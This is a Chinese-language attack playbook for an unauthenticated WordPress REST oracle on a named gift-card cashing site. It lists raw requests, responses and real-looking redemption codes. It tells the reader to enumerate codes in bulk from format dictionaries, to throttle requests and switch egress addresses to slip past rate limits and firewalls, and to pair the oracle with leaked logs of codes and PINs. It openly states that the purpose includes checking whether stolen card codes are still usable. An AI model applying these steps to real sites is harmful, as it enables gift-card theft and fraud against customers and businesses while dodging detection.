# WordPress REST 兑换码存在性 Oracle（validate-{brand}-code / unique-redemption/v1/check）

## 前置条件
- 目标为 WordPress 站点（`?rest_route=` 路由风格、401 响应体 `rest_forbidden` 可佐证）。
- 存在自定义 REST 路由：`/giftocash/v1/validate-{apple,verizon,flash,best-buy,home-depot}-code` 与 `/unique-redemption/v1/check`。
- 无需任何凭据/Cookie，匿名 GET 即可触发。

## 请求（原样实测包）
### 1) 不存在的码（oracle 为假）
```
GET /?rest_route=/unique-redemption/v1/check&code=ZZZNOTEXIST999 HTTP/1.1
Host: mygiftocash.com
```
→ 200 `{"ok":true,"exists":false}`

### 2) 已提交的码（oracle 为真）
```
GET /?rest_route=/giftocash/v1/validate-verizon-code&code=9029609300 HTTP/1.1
Host: mygiftocash.com
```
→ 200 `{"valid":false,"exists":true,"error":"This redemption code has already been submitted. Please use a different code.","code":"9029609300"}`

（另一实测已提交码：Nxidjcncnsjd → 同样 exists:true）

### 3) 未提交但格式合法的码（valid:true 且 exists:false）
```
GET /?rest_route=/giftocash/v1/validate-verizon-code&code=0000000001 HTTP/1.1
Host: mygiftocash.com
```
→ 200 `{"valid":true,"exists":false,"error":"","code":"0000000001"}`

## 判据
- `exists:true` + valid:false + "has already been submitted" 提示 = 该兑换码已在业务库中（已被客户提交/兑现）。
- `exists:false` + valid:true = 格式合法但未提交；unique-redemption 返回 `ok:true,exists:false` = 码不存在。
- 真假回显区分明确（HTTP 均 200，靠 JSON 字段区分），可直接批量枚举。

## 批量枚举
- 按已知卡码格式构造字典（如 Verizon 为 10 位纯数字），curl/python 逐条 GET，单线程低速（≥2s 间隔）避免触发风控。
- validate 路由按品牌分支：apple / verizon / flash / best-buy / home-depot，按码格式选对应品牌路由。

## 与其他漏洞的联动
- 配合 webroot 日志泄露（error_log/debug.log 中 Contact Form 7 记录的兑换码/PIN），可用本 oracle 逐条确认哪些码"已被提交"。
- 也可独立用于验证任意卡码是否已被兑现（盗取卡码可用性判定）。

## 失败时的常见原因
- 返回 401 `rest_forbidden`：站点已给该路由挂了 permission_callback（对照组管理路由 hyve/v1/*、redirection/v1/log、code-snippets/v1/snippets 在本站即如此），本条不成立。
- 返回 404 `rest_no_route`：路由前缀不同或被改写，先枚举 WP REST 路由（/?rest_route=/）。
- exists 字段对已提交/未提交码返回相同值（无区分度）：oracle 不成立，放弃。
- CDN/WAF 限速：降低频率或换出口。

## 证伪条件
若对已提交码与随机码返回的 exists 标志相同（无区分度），则该 oracle 不成立。